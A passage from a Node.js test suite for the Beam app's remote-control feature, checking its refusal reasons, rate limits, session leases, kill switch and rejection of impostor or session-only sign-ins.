    Object.assign(peer('desk'), { CurAddr: '', Relay: 'nyc' });
    await look();
    assert.equal(await ask(), undefined, 'the PC through a relay: nothing');
    peer('desk').CurAddr = '198.51.100.7:41641';
    await look();
    assert.equal(await ask(), 25, 'both back where they tested');
    pcEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control refusals: every reason, session-only sign-ins, the rate limit, bad signals, and the kill switch', async () => {
  const t = await rcSetup('rc-refuse');
  try {
    const { s, K, pc, laptop, phone, other, status, rc, start } = t;
    const why = async (h, device) => { const r = await start(h, device); return [r.status, r.json?.reason]; };
    assert.deepEqual(await why(laptop, 'nosuchdevice1'), [404, undefined]);
    assert.equal((await rc('POST', 'sessions', laptop, { pc: 'rcdesk00001' })).status, 400);
    assert.deepEqual(await why(laptop), [409, 'not-allowed'], 'the switch is off');
    await status(pc, { remoteControl: true, locked: false });
    assert.deepEqual(await why(pc), [409, 'self']);
    assert.deepEqual(await why(laptop, 'rcphone0001'), [409, 'not-allowed'], 'only Windows PCs');
    await status(pc, { locked: true });
    let r = await start(laptop);
    assert.deepEqual([r.status, r.json.reason, r.headers['cache-control']], [409, 'locked', 'no-store']);
    await status(pc, { locked: false });
    assert.deepEqual(await why(laptop), [409, 'offline'], 'the PC has no event stream');
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    r = await start(laptop);
    assert.equal(r.status, 201);
    assert.deepEqual(await why(phone), [409, 'busy'], 'one session per PC');
    const again = await start(laptop);
    assert.equal(again.status, 201, 'the same viewer again (it reloaded) takes over');
    assert.deepEqual((await pcEv.wait('rc-end', d => d.id === r.json.id, 1000)).data.reason, 'stopped');
    await pcEv.wait('rc-request', d => d.id === again.json.id, 1000);
    await rc('POST', `sessions/${again.json.id}/end`, laptop);
    // A device that reaches Beam without Tailscale: no address to check the peer against.
    const lan = app(K, 'rclan000001', 'LAN laptop', 'windows', { ...from('192.168.1.50'), 'X-Beam-App-Version': '1.6.0', 'X-Beam-Profile': 'f7f7f7f7f7f7f7f7' });
    await s.req('GET', '/api/me', { headers: lan });
    assert.deepEqual(await why(lan), [409, 'no-tailscale']);
    // A session-only (borrowed computer) sign-in: never.
    await post(s, '/api/password', { password: 'rc session pass' }, laptop);
    const login = await post(s, '/api/login', { secret: 'rc session pass', remember: false }, { ...sameOrigin, Cookie: 'beam_device_id=rcborrow001' });
    assert.equal(login.status, 204);
    const borrowed = cookie(cookieValue(login), 'rcborrow001', { ...sameOrigin, 'X-Beam-Platform': 'web', 'X-Beam-Device': 'Library PC', ...from('100.64.91.77') });
    r = await s.req('POST', '/api/rc/sessions', { headers: json(borrowed), body: '{"device":"rcdesk00001"}' });
    assert.deepEqual([r.status, r.json.reason], [403, 'temporary']);
    for (const [method, route] of [['GET', 'sessions'], ['POST', 'disable'], ['POST', 'sessions/0123456789abcdef/end']]) {
      r = await s.req(method, `/api/rc/${route}`, { headers: json(borrowed), ...(method === 'POST' && { body: '{"device":"rcdesk00001"}' }) });
      assert.deepEqual([r.status, r.json.reason], [403, 'temporary'], route);
    }
    // About 10 requests a minute per device, then 429 with Retry-After.
    const statuses = [];
    for (let i = 0; i < 11; i++) statuses.push((await start(other, 'nosuchdevice1')).status);
    assert.deepEqual(statuses, [...Array(10).fill(404), 429]);
    r = await start(other);
    assert.ok(r.status === 429 && Number(r.headers['retry-after']) >= 1, 'with Retry-After');
    // Signals: only its parties, the right roles, sizes and counts.
    const sid = (await start(laptop)).json.id;
    const sig = (h, body) => rc('POST', `sessions/${sid}/signal`, h, body);
    assert.equal((await sig(phone, { kind: 'restart' })).status, 404, 'not one of its parties');
    assert.equal((await sig(laptop, { kind: 'shout' })).status, 400);
    assert.equal((await sig(laptop, { kind: 'offer', sdp: 'v=0' })).status, 400, 'only the PC offers');
    assert.equal((await sig(pc, { kind: 'answer', sdp: 'v=0' })).status, 400, 'only the viewer answers');
    assert.equal((await sig(pc, { kind: 'offer' })).status, 400, 'an offer needs its SDP');
    assert.equal((await sig(pc, { kind: 'offer', sdp: 'x'.repeat(64 * 1024 + 1) })).status, 413);
    assert.equal((await sig(pc, { kind: 'candidates', candidates: Array.from({ length: 21 }, () => ({ candidate: '' })) })).status, 400, 'at most 20 a signal');
    assert.equal((await sig(pc, { kind: 'candidates', candidates: [{ candidate: 'c'.repeat(257) }] })).status, 400, 'at most 256 characters');
    assert.equal((await sig(pc, { kind: 'candidates', candidates: [{ candidate: 5 }] })).status, 400);
    assert.equal((await rc('POST', `sessions/${sid}/lease`, laptop)).status, 404, 'only the PC leases');
    assert.equal((await rc('POST', 'sessions/0123456789abcdef/lease', pc)).status, 404);
    assert.equal((await rc('POST', `sessions/${sid}/end`, laptop, { reason: 'bored' })).status, 400);
    assert.equal((await rc('POST', `sessions/${sid}/lease`, pc)).status, 200);
    let n = 0;
    while ((r = await sig(laptop, { kind: 'restart' })).status === 204) n++;
    assert.deepEqual([n, r.status, r.json.reason], [300, 429, 'signals'], 'at most 300 signals a session');
    // Any signed-in device can end any session (Settings: "End").
    assert.equal((await rc('POST', `sessions/${sid}/end`, phone)).status, 204);
    assert.deepEqual((await pcEv.wait('rc-end', d => d.id === sid, 1000)).data, { id: sid, reason: 'stopped', from: 'rcphone0001', by: 'Pixel' });
    assert.equal((await rc('POST', 'sessions/0123456789abcdef/end', phone)).status, 404);
    assert.match(s.out, /Refused remote control of Desktop for Robin Laptop: Remote control is off on Desktop/);
    pcEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control: a session whose lease is late ends (rc-end "lease"); a restart forgets sessions (lease 404)', async () => {
  const t = await rcSetup('rc-lease', { env: { BEAM_TEST_RC_LEASE_MS: '1000' } });
  try {
    const { pc, laptop, status, rc, start } = t;
    await status(pc, { remoteControl: true });
    let pcEv = await openEvents(t.s.port, pc, '/api/events?mode=background');
    const lapEv = await openEvents(t.s.port, laptop, '/api/events?mode=background');
    for (const e of [pcEv, lapEv]) await e.wait('hello');
    const id = (await start(laptop)).json.id;
    for (let i = 0; i < 3; i++) {
      await sleep(600);
      assert.equal((await rc('POST', `sessions/${id}/lease`, pc)).status, 200, 'leases keep it going');
    }
    const last = Date.now();
    for (const e of [pcEv, lapEv]) assert.deepEqual((await e.wait('rc-end', d => d.id === id, 3000)).data, { id, reason: 'lease', from: null, by: null });
    assert.ok(Date.now() - last >= 800, `not before the lease is late (${Date.now() - last} ms)`);
    assert.equal((await rc('POST', `sessions/${id}/lease`, pc)).status, 410);
    // A restart forgets every session: the PC's next lease gets 404, and it ends it.
    const id2 = (await start(laptop)).json.id;
    pcEv.close();
    lapEv.close();
    await t.s.stop();
    t.s = await startServer('rc-lease', 8791, { keep: true, env: t.env });
    assert.equal((await rc('POST', `sessions/${id2}/lease`, pc)).status, 404);
    pcEv = await openEvents(t.s.port, pc);
    await pcEv.wait('hello');
    assert.deepEqual((await rc('GET', 'sessions', laptop)).json.sessions, []);
    assert.equal((await t.start(laptop)).status, 201, 'remote control stays tied to the PC across the restart');
    pcEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control ends when a party is removed, merged away, switches it off, or it is turned off from elsewhere', async () => {
  const t = await rcSetup('rc-hooks');
  try {
    const { s, K, pc, laptop, phone, status, rc, start } = t;
    await status(pc, { remoteControl: true });
    let pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    const phoneEv = await openEvents(s.port, phone, '/api/events?mode=background');
    for (const e of [pcEv, phoneEv]) await e.wait('hello');
    const live = async h => {
      const r = await start(h);
      assert.equal(r.status, 201, r.body);
      assert.equal((await rc('POST', `sessions/${r.json.id}/lease`, pc)).status, 200);
      return r.json.id;
    };
    // The viewer is removed (from another device): the PC hears "revoked" at once.
    let id = await live(laptop);
    assert.equal((await s.req('DELETE', '/api/devices/rclaptop001', { headers: phone })).status, 204);
    assert.deepEqual((await pcEv.wait('rc-end', d => d.id === id, 1000)).data, { id, reason: 'revoked', from: null, by: null });
    // The PC reports its switch off: its sessions end.
    id = await live(phone);
    await status(pc, { remoteControl: false });
    assert.deepEqual((await phoneEv.wait('rc-end', d => d.id === id, 1000)).data, { id, reason: 'revoked', from: 'rcdesk00001', by: 'Desktop' });
    // Turned off from another device: rc-disable to the PC, its session ends, and it can't be controlled until the
    // PC reports the switch off; until then it hears rc-disable again when it connects or says the switch is on.
    await status(pc, { remoteControl: true });
    id = await live(phone);
    let r = await rc('POST', 'disable', phone, { device: 'rcdesk00001' });
    assert.equal(r.status, 202);
    assert.deepEqual((await pcEv.wait('rc-disable', () => true, 1000)).data, { from: 'rcphone0001', by: 'Pixel' });
    assert.deepEqual((await phoneEv.wait('rc-end', d => d.id === id, 1000)).data, { id, reason: 'revoked', from: 'rcphone0001', by: 'Pixel' });
    const can = async () => (await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(d => d.id === 'rcdesk00001').can.remoteControl;
    assert.equal(await can(), false);
    assert.deepEqual((await start(phone)).json.reason, 'not-allowed');
    pcEv.close();
    await sleep(200);
    pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('rc-disable', () => true, 1000);
    await status(pc, { remoteControl: true }); // a PC that hasn't caught up
    await waitFor(() => pcEv.events.filter(e => e.event === 'rc-disable').length === 2, 1000);
    await status(pc, { remoteControl: false }); // done
    await status(pc, { remoteControl: true }); // turned on again at the PC itself: allowed
    assert.equal(await can(), true);
    await sleep(200);
    assert.equal(pcEv.events.filter(e => e.event === 'rc-disable').length, 2);
    assert.match(s.out, /Pixel turned off remote control on Desktop/);
    // Merged away: the PC's app reinstalled (a new id on the same machine) ends the old id's sessions.
    id = await live(phone);
    pcEv.close();
    await sleep(300);
    const pc2 = app(K, 'rcdesk00002', 'Desktop', 'windows', { ...from(RC_NET.pc.ip4), 'X-Beam-App-Version': '1.6.0', 'X-Beam-Profile': RC_PROFILE.pc });
    await s.req('GET', '/api/me', { headers: pc2 });
    assert.deepEqual((await phoneEv.wait('rc-end', d => d.id === id, 1000)).data.reason, 'revoked');
    await waitFor(() => /Linked "Desktop" to "Desktop" \(reinstalled app\)/.test(s.out), 5000);
    phoneEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control: a reinstalled PC (merged into a new id) keeps a pending disable and reports its own switch and lock', async () => {
  const t = await rcSetup('rc-merge');
  try {
    const { s, K, pc, phone, status, rc, start } = t;
    await status(pc, { remoteControl: true, locked: false });
    let pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    assert.equal((await rc('POST', 'disable', phone, { device: 'rcdesk00001' })).status, 202);
    pcEv.close();
    await sleep(300);
    const pc2 = app(K, 'rcdesk00002', 'Desktop', 'windows', { ...from(RC_NET.pc.ip4), 'X-Beam-App-Version': '1.6.0', 'X-Beam-Profile': RC_PROFILE.pc });
    await s.req('GET', '/api/me', { headers: pc2 });
    const dev = async () => (await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(d => d.id === 'rcdesk00002');
    let d = await dev();
    assert.deepEqual([d.can.remoteControl, d.status.remoteControl, d.status.locked], [false, undefined, undefined], 'the switch and lock are not inherited');
    pcEv = await openEvents(s.port, pc2, '/api/events?mode=background');
    assert.deepEqual((await pcEv.wait('rc-disable', () => true, 1000)).data, { from: 'rcphone0001', by: 'Pixel' }, 'the pending disable moved with it');
    await status(pc2, { remoteControl: true }); // the reinstalled app still has its switch on
    await waitFor(() => pcEv.events.filter(e => e.event === 'rc-disable').length === 2, 1000);
    assert.deepEqual((await start(phone, 'rcdesk00002')).json.reason, 'not-allowed');
    await status(pc2, { remoteControl: false });
    await status(pc2, { remoteControl: true });
    d = await dev();
    assert.equal(d.can.remoteControl, true);
    pcEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control: a sign-in naming the PC\'s device id from another machine or Windows account can\'t act as the PC', async () => {
  const t = await rcSetup('rc-impostor');
  try {
    const { s, pc, laptop, phone, status, rc, start } = t;
    await status(pc, { remoteControl: true, locked: false });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    // A pairing link redeemed by another machine, naming the PC's id (an owner made the link).
    const pair = (await s.req('GET', '/api/pair', { headers: phone })).json;
    const imp = {
      Authorization: `Bearer ${pair.key}`, 'X-Beam-Device-Id': 'rcdesk00001', 'X-Beam-Device': 'Desktop', 'X-Beam-Platform': 'windows',
      'X-Beam-App-Version': '1.6.0', 'X-Beam-Profile': RC_PROFILE.pc, ...from('100.64.91.66'),
    };
    assert.equal((await s.req('GET', '/api/me', { headers: imp })).status, 200);
    const impEv = await openEvents(s.port, imp, '/api/events?mode=background');
    await impEv.wait('hello');
    // It can't report the switch or the lock as the PC (so it can't clear a pending disable either).
    let r = await status(imp, { remoteControl: false });
    assert.deepEqual([r.status, r.json.reason], [403, 'machine']);
    assert.equal((await status(imp, { locked: true })).status, 403);
    // Sessions still go to the real PC: its attested address, its stream only.
    r = await start(laptop);
    assert.equal(r.status, 201, r.body);
    assert.deepEqual([r.json.host.ip4, r.json.host.ip6], [RC_NET.pc.ip4, RC_NET.pc.ip6]);
    const id = r.json.id;
    await pcEv.wait('rc-request', d => d.id === id, 1000);
    // ...and only the real PC may lease, offer or say "not on my list".
    assert.deepEqual([(await rc('POST', `sessions/${id}/lease`, imp)).status, (await rc('POST', `sessions/${id}/signal`, imp, { kind: 'offer', sdp: 'v=0 fake' })).status], [403, 403]);
    assert.equal((await rc('POST', `sessions/${id}/lease`, pc)).status, 200);
    // Another Windows account on the PC's own machine isn't the PC either.
    const otherAccount = { ...pc, 'X-Beam-Profile': 'e5e5e5e5e5e5e5e5' };
    assert.equal((await status(otherAccount, { remoteControl: false })).status, 403);
    assert.equal((await rc('POST', `sessions/${id}/lease`, otherAccount)).status, 403);
    // A Windows sign-in without its device's key can't even end it; any other device can (Settings: End).
    const end = await rc('POST', `sessions/${id}/end`, imp, { reason: 'not-listed' });
    assert.deepEqual([end.status, end.json.reason], [403, 'device-key']);
    assert.equal((await rc('POST', `sessions/${id}/end`, phone, { reason: 'not-listed' })).status, 204);
    assert.deepEqual((await pcEv.wait('rc-end', d => d.id === id, 1000)).data, { id, reason: 'stopped', from: 'rcphone0001', by: 'Pixel' });
    await sleep(200);
    assert.ok(!impEv.events.some(e => e.event.startsWith('rc-')), 'the impostor heard nothing about remote control');
    assert.match(s.out, /Refused a remote control request as Desktop from another machine or Windows account \(100\.64\.91\.66\)/);
    // The PC's own app at a new address of the same Tailscale node (the same StableID) is still the PC.
    const moved = { ...pc, ...from('100.64.91.11') };
    assert.equal((await status(moved, { remoteControl: true })).status, 204);
    assert.match(s.out, /Desktop's remote control follows its Tailscale machine to 100\.64\.91\.11/);
    assert.equal((await start(laptop)).json.host.ip4, '100.64.91.11');
    pcEv.close();
    impEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control is for an app\'s own sign-in or a browser signed in with a link, an approval, the password or the key; (1.25) an automatic one once approved', async () => {
  const t = await rcSetup('rc-eligible', { env: { BEAM_TAILSCALE_OWNERS: RC_USER } });
  try {
    const { s, K, pc, laptop, phone, status, rc } = t;
    await status(pc, { remoteControl: true });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    const lapEv = await openEvents(s.port, laptop, '/api/events?mode=background'); // the laptop's app is online
    for (const e of [pcEv, lapEv]) await e.wait('hello');
    const startWith = h => s.req('POST', '/api/rc/sessions', { headers: { 'Content-Type': 'application/json', ...h }, body: '{"device":"rcdesk00001"}' });
    const allowed = async (h, label) => {
      const r = await startWith(h);
      assert.equal(r.status, 201, `${label}: ${r.body}`);
      return r.json.id;
    };
    const refused = async (h, label, reason = 'sign-in') => {
      const r = await startWith(h);
      assert.deepEqual([r.status, r.json?.reason], [403, reason], label);
    };
    // Someone else on the laptop (another Windows account) opens Beam in a browser: Tailscale vouches for the
    // machine, which is the user's account, so the browser signs in by Tailscale identity; same-machine linking
    // then merges it into the laptop app's id. The sign-in decides, not the id: refused (1.25: until it's approved).
    const tsWeb = await post(s, '/api/autopair', { client: 'web' }, { ...sameOrigin, Cookie: 'beam_device_id=rctsweb0001', ...viaServe(RC_NET.laptop.ip4, RC_USER) });
    assert.deepEqual([tsWeb.status, tsWeb.json.via], [200, 'tailscale'], tsWeb.body);
    const tsBrowser = { Cookie: `__Host-beam_key=${hostCookieValue(tsWeb)}; beam_device_id=rctsweb0001`, ...sameOrigin, ...viaServe(RC_NET.laptop.ip4, RC_USER) };
    assert.equal((await s.req('GET', '/api/me', { headers: tsBrowser })).headers['x-beam-you'], 'rclaptop001', 'linked to the laptop app');
    await refused(tsBrowser, 'a browser signed in by Tailscale identity, merged into an app', 'trusted');
    // (audit S-1) A browser on the same machine as a running Beam app isn't signed in by that alone, even naming the
    // app's id. A browser sign-in traded on (here the Tailscale one's) still can't control a PC.
    const ap = await post(s, '/api/autopair', { client: 'web', deviceId: 'rclaptop001' }, { ...sameOrigin, ...from(RC_NET.laptop.ip4) });
    assert.deepEqual([ap.status, ap.json.reason], [403, 'no-identity'], 'same-machine autopair: refused');
    const linked = await post(s, '/api/login', { secret: hostCookieValue(tsWeb) }, { ...sameOrigin, Cookie: 'beam_device_id=rclinked001' });
    assert.equal(linked.status, 204);
    await refused({ Cookie: `beam_key=${cookieValue(linked)}; beam_device_id=rclinked001`, ...sameOrigin, ...from('100.64.91.79') }, 'a link made from it', 'trusted');
    // The CLI, even with a pairing link.
    const cliKey = (await s.req('GET', '/api/pair', { headers: phone })).json.key;
    await refused({ Authorization: `Bearer ${cliKey}`, 'X-Beam-Device-Id': 'rccli000001', 'X-Beam-Device': 'beam-cli', 'X-Beam-Platform': 'cli', ...from('100.64.91.83') }, 'the CLI');
    // A Beam app's own requests must say which Windows account they come from.
    await refused(app(K, 'rcbare00001', 'Bare', 'windows', { ...from('100.64.91.80'), 'X-Beam-App-Version': '1.6.0' }), 'an app without X-Beam-Profile', 'profile');
    // Allowed: a Windows app's own sign-in (here by Tailscale identity, for a new device) once it shows its device key...
    const KEY = deviceKey();
    const appSignIn = await post(s, '/api/autopair', { client: 'app', name: 'Work Laptop', platform: 'windows' }, viaServe(RC_NET.laptop.ip4, RC_USER));
    assert.deepEqual([appSignIn.status, appSignIn.json.via], [200, 'tailscale'], appSignIn.body);
    const winId = appSignIn.json.you;
    const winApp = { Authorization: `Bearer ${appSignIn.json.key}`, 'X-Beam-Device-Id': winId, 'X-Beam-Platform': 'windows', 'X-Beam-Profile': 'acacacacacacacac', 'X-Beam-App-Version': '1.6.0', ...from(RC_NET.laptop.ip4) };
    await refused(winApp, 'a Windows sign-in without its device key', 'device-key');
    // (1.25) ...approved on a trusted device (here the laptop's master key): Tailscale made that sign-in by itself.
    await refused({ ...winApp, 'X-Beam-Device-Key': KEY }, "the Windows app's own sign-in by Tailscale identity, not approved yet", 'trusted');
    const approve = await s.req('PUT', `/api/devices/${winId}/trust`, { headers: json(laptop), body: '{"trusted":true}' });
    assert.deepEqual([approve.status, approve.json.trusted], [200, true], approve.body);
    let id = await allowed({ ...winApp, 'X-Beam-Device-Key': KEY }, "the Windows app's own sign-in, with its device key");
    await rc('POST', `sessions/${id}/end`, pc);
    // ...the Android app's own sign-in (a pairing link), exchanged for its remote-control activity's cookie (POST
    // /api/login with it in the body, as the app does: since 1.7.3 /?key= takes only an unused pairing key)...
    const phoneKey = (await s.req('GET', '/api/pair', { headers: laptop })).json.key;
    const phoneApp = { Authorization: `Bearer ${phoneKey}`, 'X-Beam-Device-Id': 'rcphone0001', 'X-Beam-Platform': 'android', 'X-Beam-Profile': RC_PROFILE.phone, 'X-Beam-App-Version': '1.6.0', ...from(RC_NET.phone.ip6) };
    assert.equal((await s.req('GET', '/api/me', { headers: phoneApp })).status, 200);
    assert.ok(!cookieValue(await s.req('GET', `/?key=${encodeURIComponent(phoneKey)}`, { headers: { Cookie: 'beam_device_id=rcphone0001', ...from(RC_NET.phone.ip6) } })), 'not as a link');
    const exchange = await post(s, '/api/login', { secret: phoneKey }, { 'X-Beam-Device-Id': 'rcphone0001', 'X-Beam-Platform': 'android', ...from(RC_NET.phone.ip6) });
    assert.equal(exchange.status, 204, exchange.body);
    const activity = { Cookie: `beam_key=${cookieValue(exchange)}; beam_device_id=rcphone0001`, 'X-Beam-Platform': 'android', ...sameOrigin, ...from(RC_NET.phone.ip6) };
    id = await allowed(activity, "the Android activity's exchange token");
    await rc('POST', `sessions/${id}/end`, pc);
    // ...a browser signed in with the password...
    await post(s, '/api/password', { password: 'rc eligible pass' }, laptop);
    const login = await post(s, '/api/login', { secret: 'rc eligible pass' }, { ...sameOrigin, Cookie: 'beam_device_id=rcbrowse002' });
    id = await allowed({ Cookie: `beam_key=${cookieValue(login)}; beam_device_id=rcbrowse002`, ...sameOrigin, ...from('100.64.91.82') }, 'a browser signed in with the password');
    await rc('POST', `sessions/${id}/end`, pc);
    // ...and the Windows app's viewer window, which uses the app's own sign-in as its cookie (X-Beam-Platform
    // windows, no X-Beam-Profile). The viewer's events reach that sign-in's streams only.
    // Its pages carry no key themselves; the app adds X-Beam-Device-Key to their /api/ requests (a copied sign-in
    // alone, as a cookie, gets nowhere).
    const copied = { Cookie: `beam_key=${appSignIn.json.key}`, 'X-Beam-Device-Id': winId, 'X-Beam-Platform': 'windows', ...sameOrigin, ...from(RC_NET.laptop.ip4) };
    await refused(copied, "the app's key-bound sign-in as a cookie, without the key", 'device-key');
    for (const route of ['sessions', 'disable']) {
      const r = await s.req(route === 'sessions' ? 'GET' : 'POST', `/api/rc/${route}`, { headers: { 'Content-Type': 'application/json', ...copied }, ...(route === 'disable' && { body: '{"device":"rcdesk00001"}' }) });
      assert.deepEqual([r.status, r.json.reason], [403, 'device-key'], route);
    }
    const viewerWindow = { ...copied, 'X-Beam-Device-Key': KEY };
    const winEv = await openEvents(s.port, viewerWindow);
    // The master key acting as that device must show the key too; with it, it is another sign-in of the same device.
    const asWin = app(K, winId, 'Work Laptop', 'windows', { 'X-Beam-Profile': 'acacacacacacacac', ...from(RC_NET.laptop.ip4) });
    assert.deepEqual([(await s.req('GET', '/api/me', { headers: asWin })).status], [403]);
    const otherSignIn = { ...asWin, 'X-Beam-Device-Key': KEY };
    const otherEv = await openEvents(s.port, otherSignIn);
    for (const e of [winEv, otherEv]) await e.wait('hello');
    id = await allowed(viewerWindow, "the Windows app's viewer window");
    await pcEv.wait('rc-request', d => d.id === id, 1000);
    await rc('POST', `sessions/${id}/lease`, pc);
    await rc('POST', `sessions/${id}/signal`, pc, { kind: 'offer', sdp: 'v=0 for the window' });
    await winEv.wait('rc-signal', d => d.id === id && d.kind === 'offer', 1000);
    // The device's other sign-in is the same device, but not the session's viewer.
    await sleep(200);
    assert.ok(!otherEv.events.some(e => e.event === 'rc-signal'), "another sign-in of the same device doesn't get the viewer's events");
    assert.equal((await rc('POST', `sessions/${id}/signal`, otherSignIn, { kind: 'answer', sdp: 'v=0 hijack' })).status, 404, '...nor may it answer');
    const r = await s.req('POST', `/api/rc/sessions/${id}/signal`, { headers: { 'Content-Type': 'application/json', ...viewerWindow }, body: '{"kind":"answer","sdp":"v=0 answer"}' });
    assert.equal(r.status, 204);
    await pcEv.wait('rc-signal', d => d.id === id && d.kind === 'answer', 1000);
    for (const e of [pcEv, lapEv, winEv, otherEv]) e.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control and sign-ins from before 1.6: an app\'s is the app\'s once the app uses it; (1.25) one Tailscale made, an app\'s or a browser\'s, counts once approved', async () => {
  const t = await rcSetup('rc-legacy', { env: { BEAM_TAILSCALE_OWNERS: RC_USER } });
  try {
    // (1.25: an app of its own, on a machine of its own; one naming the laptop's id, which has a trusted sign-in, gets
    // another id, and a new app with the laptop's Windows account would take the laptop over as a reinstall)
    const appSignIn = await post(t.s, '/api/autopair', { client: 'app', deviceId: 'rcoldapp001', name: 'Old Laptop', platform: 'windows' }, viaServe(RC_NET.fresh.ip4, RC_USER));
    const webSignIn = await post(t.s, '/api/autopair', { client: 'web' }, { ...sameOrigin, Cookie: 'beam_device_id=rcoldweb001', ...viaServe(RC_NET.other.ip4, RC_USER) });
    assert.deepEqual([appSignIn.status, webSignIn.status], [200, 200]);
    await t.status(t.pc, { remoteControl: true });
    await sleep(500); // tokens.json and devices.json are written (the server is stopped hard)
    await t.s.stop();
    // What 1.5 wrote: no platform with the tokens.
    const file = path.join(t.s.data, 'tokens.json');
    const store = JSON.parse(fs.readFileSync(file, 'utf8'));
    for (const tok of Object.values(store.tokens)) {
      delete tok.platform;
      delete tok.keyHash;
      delete tok.claimed;
      delete tok.trusted;
    }
    fs.writeFileSync(file, JSON.stringify(store));
    t.s = await startServer('rc-legacy', 8791, { keep: true, env: t.env });
    const pcEv = await openEvents(t.s.port, t.pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    const startWith = h => t.s.req('POST', '/api/rc/sessions', { headers: { 'Content-Type': 'application/json', ...h }, body: '{"device":"rcdesk00001"}' });
    let r = await startWith({ Cookie: `__Host-beam_key=${hostCookieValue(webSignIn)}; beam_device_id=rcoldweb001`, ...sameOrigin, ...viaServe(RC_NET.other.ip4, RC_USER) });
    assert.deepEqual([r.status, r.json.reason], [403, 'trusted'], 'a browser signed in by Tailscale identity');
    const lapApp = { Authorization: `Bearer ${appSignIn.json.key}`, 'X-Beam-Device-Id': 'rcoldapp001', 'X-Beam-Platform': 'windows', 'X-Beam-Profile': 'e5e5e5e5e5e5e5e5', 'X-Beam-App-Version': '1.6.0', 'X-Beam-Device-Key': deviceKey(), ...from(RC_NET.fresh.ip4) };
    r = await startWith({ Cookie: `beam_key=${appSignIn.json.key}`, 'X-Beam-Device-Id': 'rcoldapp001', 'X-Beam-Platform': 'windows', ...sameOrigin, ...from(RC_NET.fresh.ip4) });
    assert.deepEqual([r.status, r.json.reason], [403, 'trusted'], "the app's token in a page, before the app itself has used it");
    r = await startWith(lapApp);
    assert.deepEqual([r.status, r.json.reason], [403, 'trusted'], "the app's own requests: Tailscale made that sign-in, never used with the key before 1.25");
    await sleep(600);
    const saved = JSON.parse(fs.readFileSync(file, 'utf8'));
    const tok = Object.values(saved.tokens).find(x => x.device === 'rcoldapp001' && x.via === 'tailscale');
    assert.equal(tok?.platform, 'windows', 'remembered');
    assert.match(tok?.keyHash || '', /^[a-f0-9]{64}$/, 'key-bound on its first 1.6 request');
    assert.match(t.s.out, /Old Laptop's Beam app proves itself with its device key from now on/);
    const approve = await t.s.req('PUT', '/api/devices/rcoldapp001/trust', { headers: json(t.phone), body: '{"trusted":true}' });
    assert.deepEqual([approve.status, approve.json.trusted], [200, true], approve.body);
    r = await startWith(lapApp);
    assert.equal(r.status, 201, `approved: ${r.body}`);
    pcEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control signals: the viewer waits for the PC; candidates are short and few; at most 512 KB a session', async () => {
  const t = await rcSetup('rc-flood');
  try {
    const { s, pc, laptop, status, rc, start } = t;
    await status(pc, { remoteControl: true });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    const lapEv = await openEvents(s.port, laptop, '/api/events?mode=background');
    for (const e of [pcEv, lapEv]) await e.wait('hello');
    const id = (await start(laptop)).json.id;
    const sig = (h, body) => rc('POST', `sessions/${id}/signal`, h, body);
    let r = await sig(laptop, { kind: 'candidates', candidates: [{ candidate: 'candidate:1 1 udp 1 100.64.91.2 5000 typ host' }] });
    assert.deepEqual([r.status, r.json.reason], [409, 'waiting'], 'nothing from the viewer before the PC accepts');
    assert.equal((await sig(laptop, { kind: 'restart' })).status, 409);
    assert.equal((await rc('POST', `sessions/${id}/lease`, pc)).status, 200);
    assert.equal((await sig(laptop, { kind: 'candidates', candidates: Array.from({ length: 20 }, (_, i) => ({ candidate: `candidate:${i} ${'c'.repeat(240)}`, sdpMid: '0', sdpMLineIndex: 0 })) })).status, 204);
    let sent = 0;
    while ((r = await sig(pc, { kind: 'offer', sdp: `v=0 ${'s'.repeat(60 * 1024)}` })).status === 204) sent++;
    assert.deepEqual([sent, r.status, r.json.reason], [8, 429, 'signals'], 'about 512 KB a session');
    await waitFor(() => lapEv.events.filter(e => e.event === 'rc-signal' && e.data.kind === 'offer').length === 8, 2000);
    assert.ok(!lapEv.closed && !pcEv.closed, 'both streams kept up');
    pcEv.close();
    lapEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control: rc-sessions skips session-only sign-ins; a viewer removed while whois answers gets no session', async () => {
  const t = await rcSetup('rc-recheck');
  try {
    const { s, K, pc, laptop, phone, status, start } = t;
    await status(pc, { remoteControl: true });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    const watch = await openEvents(s.port, t.other);
    await post(s, '/api/password', { password: 'rc session pass 2' }, laptop);
    const login = await post(s, '/api/login', { secret: 'rc session pass 2', remember: false }, { ...sameOrigin, Cookie: 'beam_device_id=rcborrow002' });
    const borrowed = cookie(cookieValue(login), 'rcborrow002', { ...sameOrigin, 'X-Beam-Platform': 'web', ...from('100.64.91.81') });
    const tempEv = await openEvents(s.port, borrowed);
    for (const e of [pcEv, watch, tempEv]) await e.wait('hello');
    const id = (await start(laptop)).json.id;
    await watch.wait('rc-sessions', d => d.sessions.some(x => x.id === id), 1500);
    await sleep(300);
    assert.ok(!tempEv.events.some(e => e.event === 'rc-sessions'), 'not to a session-only sign-in');
    await t.rc('POST', `sessions/${id}/end`, laptop);
    // A new viewer whose whois takes a while is removed meanwhile: 401, and the PC hears nothing.
    const fresh = app(K, 'rcfresh0001', 'New Laptop', 'windows', { ...from(RC_NET.fresh.ip4), 'X-Beam-App-Version': '1.6.0', 'X-Beam-Profile': 'f8f8f8f8f8f8f8f8' });
    await s.req('GET', '/api/me', { headers: fresh });
    t.ts.delay = 800;
    const pending = start(fresh);
    await sleep(300);
    assert.equal((await s.req('DELETE', '/api/devices/rcfresh0001', { headers: phone })).status, 204);
